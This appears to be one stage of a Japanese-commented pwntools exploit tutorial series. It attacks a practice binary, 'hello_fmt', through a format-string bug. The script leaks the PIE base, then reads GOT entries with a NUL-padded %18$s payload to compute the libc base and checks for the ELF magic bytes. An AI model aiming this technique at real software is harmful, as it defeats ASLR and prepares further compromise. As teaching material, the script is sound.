"""`%s` で任意の場所を読む（x64 / qemu 越し）。aarch64 の Lv19 と対（exploit_fmt_read.py の段階）。

題材は `hello_fmt`（部分 RELRO ではない Full RELRO 版）。GOT は**書けないが読める**ので、
`printf@got` の中身を `%s` で吸い出せば libc のベースが分かる。書式文字列バグが
「リーク口」としてどれだけ強いか、という段階。

x86_64 は可変長引数の 1〜5 番がレジスタ、6 番からスタック。`buf` の先頭が 6 番なので、
`buf+96` に読みたいアドレスを 8 バイト置くと、それは 18 番目の引数になる。

    payload = b"%18$s|" + b"\x00" * (96 - 7) + p64(addr)

埋めを `\x00` にするのが味噌。`scanf("%s")` は NUL を普通のバイトとして書くので、
printf 側は書式文字列の直後で止まり、余計な `A` やポインタが出力に混ざらない。
読み出しは NUL で止まるため、アドレス（上位 2 バイトが 0）は 6 バイトだけ取れる。

自己検証: libc のベースを読んだら、その先頭 4 バイトが `\\x7fELF` であることを確かめる。
「それらしい値が出た」で終わらせない。
"""
from .common import *

from . import marker as stage_marker




BIN = "hello_fmt"
MAIN_IDX = 45            # PIE + main
BUF_IDX = 6              # buf+0
PTR_OFF = 96             # ポインタを置くオフセット（18 番目の引数）
PTR_IDX = BUF_IDX + PTR_OFF // 8


def read_at(io, addr, timeout=3):
    """addr から NUL までを %s で読む。空白バイトを含むアドレスは撃てない。"""
    dst = addr.to_bytes(8, "little")
    if any(b in WS for b in dst):
        return None
    fmt = f"%{PTR_IDX}$s|".encode()
    payload = fmt + b"\x00" * (PTR_OFF - len(fmt)) + dst
    io.sendline(payload)
    raw = io.recvuntil(b"|", timeout=timeout)
    if not raw.endswith(b"|"):
        log.debug(f"read_at({addr:#x}): 区切り '|' 未着（タイムアウト／切断: {raw!r}）")
        return None
    out = raw[:-1]
    if not io.recvline(timeout=1):            # putchar('\n') を捨てる
        log.debug(f"read_at({addr:#x}): 改行待機がタイムアウト")
    return out if out else None


def main():
    elf = ELF(binary(BIN), checksec=False)
    libc = ELF(LIBC_PATH, checksec=False)
    # この段階は libc のベースを GOT の読み出しから出すので、戻り先オフセットは要らない。

    for attempt in range(1, 16):
        io = spawn(BIN, no_aslr=False)
        io.sendline(f"%{MAIN_IDX}$p".encode())
        line = io.recvline(timeout=5).decode(errors="replace").strip()
        try:
            main_v = int(line, 16)
        except ValueError:
            io.close()
            continue
        pie = main_v - elf.symbols["main"]
        if pie & 0xFFF or pie < 0x1000:
            io.close()
            continue

        # どの GOT エントリを読むか。printf のアドレスは下位バイトが 0x00 のことがあり、
        # その場合 %s は 1 バイトも出さない（NUL で止まる）。putchar なども順に試す。
        libc_base = None
        for name in ("printf", "putchar", "__libc_start_main"):
            if name not in elf.got or name not in libc.symbols:
                continue
            got_ent = pie + elf.got[name]
            raw = read_at(io, got_ent)
            if not raw or len(raw) < 6:
                print(f"  {name}@got={got_ent:#x} は {len(raw or b'')} バイトしか読めない")
                continue
            fn_addr = int.from_bytes(raw[:8].ljust(8, b"\x00"), "little")
            cand = fn_addr - libc.symbols[name]
            if cand & 0xFFF or cand < 0x1000:
                continue
            libc_base = cand
            print(f"pie={pie:#x} {name}@got={got_ent:#x} -> {fn_addr:#x} libc={cand:#x}")
            break
        if libc_base is None:
            io.close()
            continue

        magic = read_at(io, libc_base)        # libc の先頭は \x7fELF のはず
        if magic is None or not magic.startswith(b"\x7fELF"):
            print(f"attempt {attempt}: libc 先頭が読めなかった: {magic[:4] if magic else None!r}")
            io.close()
            continue

        print(f"libc 先頭 4 バイト: {magic[:4]!r} (attempt {attempt})")
        io.close()
        if b"\x7fELF" in magic:
            print(stage_marker(19))
            return 0
    print("失敗: 15 回とも条件が揃わなかった")
    return 1


def run() -> bool:
    """段階を実行して成否だけを返す（CLI が RESULT 行を出す）。

    旧スクリプトの `main()` は「成功なら return 0 / 失敗なら return 1」のもの、
    何も返さず print で終わるもの、`sys.exit(0/1)` で終わるものが混在しているので、
    3つとも同じ意味に畳む（None は成功、SystemExit はそのコード）。
    """
    try:
        rc = main()
    except SystemExit as e:
        rc = e.code if isinstance(e.code, int) else (0 if e.code is None else 1)
    if rc is None:            # 判定を返していない main は失敗扱い（以前は成功にしていた）
        log.failure("main() が成否を返していない（run() が判定できない）")
        return False
    if isinstance(rc, bool):  # True/False を返す段階（mprotect）
        return rc
    return rc == 0            # 0/1 を返す段階
